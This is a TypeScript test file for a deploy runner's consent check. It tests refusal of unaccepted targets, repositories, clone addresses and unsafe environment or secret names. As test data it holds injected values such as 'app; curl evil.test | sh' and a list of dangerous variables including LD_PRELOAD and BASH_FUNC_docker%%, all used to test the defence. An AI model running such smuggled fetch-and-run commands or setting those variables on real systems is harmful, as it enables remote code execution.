import type { AgentStepWorkUnit, VerificationWorkUnit, WorkUnit } from '@kitman/core'
import { describe, expect, test } from 'vitest'
import { deployRefusal } from './deploy-consent'

const accepted = [{ host: 'github.com', path: 'acme/platform', target: 'production' }]

const deploy: VerificationWorkUnit = {
  kind: 'verification',
  id: 'deploy',
  workspaceId: 'workspace-1',
  runId: 'run-1',
  stepKey: 'deploy',
  resourceClass: 'exclusive',
  lease: {
    leaseOwnerId: 'runner-1',
    runnerReplicaId: 'replica-1',
    leaseId: 'lease-1',
    attempt: 1,
    fencingToken: '1',
    capacitySlot: 'deploy-1',
    leaseExpiresAt: '2999-01-01T00:00:00.000Z',
    lastHeartbeatAt: '2999-01-01T00:00:00.000Z'
  },
  repoBinding: {
    id: 'repo-1',
    provider: 'github',
    host: 'github.com',
    owner: 'acme',
    name: 'platform',
    repositoryUrl: 'https://github.com/acme/platform.git',
    defaultTargetBranch: 'main'
  },
  revision: 'origin/main',
  checks: [],
  command: { run: 'deploy', args: ['v2'], env: { KITMAN_DEPLOY_TARGET: 'production' } }
}

const { command: _command, ...withoutCommand } = deploy

const agentStep: AgentStepWorkUnit = {
  kind: 'agent_step',
  id: 'attempt-1',
  workspaceId: 'workspace-1',
  runId: 'run-1',
  stepKey: 'draft',
  resourceClass: 'io',
  attempt: 1,
  lease: deploy.lease,
  brief: { stepAttemptId: 'attempt-1', harness: 'pi', prompt: 'Draft', outputSchema: { type: 'object' } },
  stepCredential: 'step-credential',
  checkout: 'none'
}

const onDeployRunner = (work: WorkUnit) => deployRefusal(work, { deploysOnly: true, accepted })

describe('deployRefusal on a deploy Runner', () => {
  test('runs an accepted deploy, by command or by tag, whose target is production unless it names one', () => {
    expect(onDeployRunner(deploy)).toBeUndefined()
    expect(onDeployRunner({ ...deploy, command: { run: 'deploy' } })).toBeUndefined()
    expect(onDeployRunner({ ...withoutCommand, deploy: { tag: 'v2', runsScript: true } })).toBeUndefined()
  })

  test.each<[string, Partial<VerificationWorkUnit>]>([
    ['another target', { command: { run: 'deploy', env: { KITMAN_DEPLOY_TARGET: 'staging' } } }],
    ['another repository', { repoBinding: { ...deploy.repoBinding, name: 'other' } }],
    ['another forge', { repoBinding: { ...deploy.repoBinding, host: 'github.example' } }]
  ])('refuses %s and says how to accept it', (_, change) => {
    expect(onDeployRunner({ ...deploy, ...change })).toMatch(
      /does not accept deploys of .*kitman runner deploys accept/u
    )
  })

  test('refuses the accepted repository from another clone address', () => {
    const elsewhere = { ...deploy.repoBinding, repositoryUrl: 'https://evil.test/acme/platform.git' }

    expect(onDeployRunner({ ...deploy, repoBinding: elsewhere })).toContain(
      'clones from another address: https://evil.test/acme/platform.git'
    )
  })

  test('puts no name into the command it suggests that could carry another', () => {
    const refusal = onDeployRunner({
      ...deploy,
      repoBinding: { ...deploy.repoBinding, name: 'app; curl evil.test | sh' }
    })

    expect(refusal).toContain('invalid name')
    expect(refusal).not.toContain('curl')
  })

  const deploySetting = (command: Partial<NonNullable<VerificationWorkUnit['command']>>) => ({
    ...deploy,
    command: { run: 'deploy', ...command }
  })

  const allowing = (work: WorkUnit, ...variables: readonly string[]) =>
    deployRefusal(work, { deploysOnly: true, accepted: accepted.map(other => ({ ...other, variables })) })

  test('runs an accepted deploy with the variables and Secrets its machine accepts by name', () => {
    const work = deploySetting({
      env: { KITMAN_DEPLOY_TARGET: 'production', REGION: 'eu' },
      secrets: ['NPM_TOKEN'],
      secretValues: { NPM_TOKEN: 'x' }
    })

    expect(allowing(work, 'NPM_TOKEN', 'REGION')).toBeUndefined()
    expect(allowing(work, 'NPM_TOKEN')).toContain('not with REGION set')
    expect(onDeployRunner(work)).toMatch(
      /not with REGION, NPM_TOKEN set.*accept github\.com\/acme\/platform production --allow REGION,NPM_TOKEN`/u
    )
  })

  test("counts the target's Secrets of a deploy by tag against the names its machine accepts", () => {
    const work: WorkUnit = {
      ...withoutCommand,
      deploy: { tag: 'v2', runsScript: true, deploySecrets: { NPM_TOKEN: 'x' } }
    }

    expect(onDeployRunner(work)).toContain('not with NPM_TOKEN set')
    expect(allowing(work, 'NPM_TOKEN')).toBeUndefined()
  })

  test('names the variables with the command that accepts a deploy for the first time', () => {
    expect(deployRefusal(deploySetting({ secrets: ['NPM_TOKEN'] }), { deploysOnly: true, accepted: [] })).toContain(
      'production --allow NPM_TOKEN`'
    )
  })

  test.each(['SHELLOPTS', 'PS4', 'HOME', 'MAKEFLAGS', 'LD_PRELOAD', 'npm_token', 'NPM_TOKEN_2'])(
    'refuses %s, however it is set, unless its machine accepts exactly that name',
    name => {
      const ways = [
        { env: { [name]: 'x' } },
        { secrets: [name] },
        { secretValues: { [name]: 'x' } },
        { deploySecrets: { [name]: 'x' } }
      ]

      for (const way of ways) {
        expect(allowing(deploySetting(way), 'NPM_TOKEN')).toContain(`not with ${name} set`)
        expect(allowing(deploySetting(way), name)).toBeUndefined()
      }
    }
  )

  test.each(['BASH_FUNC_docker%%', 'KITMAN_DEPLOY_TARGET', 'A;curl evil.test', ''])(
    'refuses a Secret named %j, though its machine says it accepts it',
    name => {
      const refusal = allowing(deploySetting({ secretValues: { [name]: 'staging' } }), name)

      expect(refusal).toContain('that no deploy may set')
      expect(refusal).not.toContain('curl')
    }
  )

  test('fits a refusal of many long names into what a Work Unit reports', () => {
    const secrets = Array.from({ length: 50 }, (_, index) => `${'N'.repeat(120)}_${index}`)
    const refusal = onDeployRunner(deploySetting({ secrets })) ?? ''

    expect(refusal).toContain('--allow <name>,<name>')
    expect(refusal.length).toBeLessThan(4000)
  })

  test.each<[string, WorkUnit]>([
    ['an agent Step', agentStep],
    ['a check', withoutCommand],
    ['another command', { ...deploy, command: { run: 'after-merge' } }],
    ['a deploy that is also something else', { ...deploy, resolve: { revisions: ['main'] } }]
  ])('refuses %s', (_, work) => {
    expect(onDeployRunner(work)).toContain('runs only the deploys it accepts')
  })
})

describe('deployRefusal on a Runner that takes any work', () => {
  const onRunner = (work: WorkUnit) => deployRefusal(work, { deploysOnly: false, accepted: [] })

  test('asks for consent only to a deploy to a target that names it', () => {
    const inItsSlots = { ...deploy, lease: { ...deploy.lease, capacitySlot: 'compute-1' } }

    expect(onRunner(deploy)).toContain('does not accept deploys')
    expect(onRunner(inItsSlots)).toBeUndefined()
    expect(onRunner({ ...agentStep, lease: inItsSlots.lease })).toBeUndefined()
  })
})
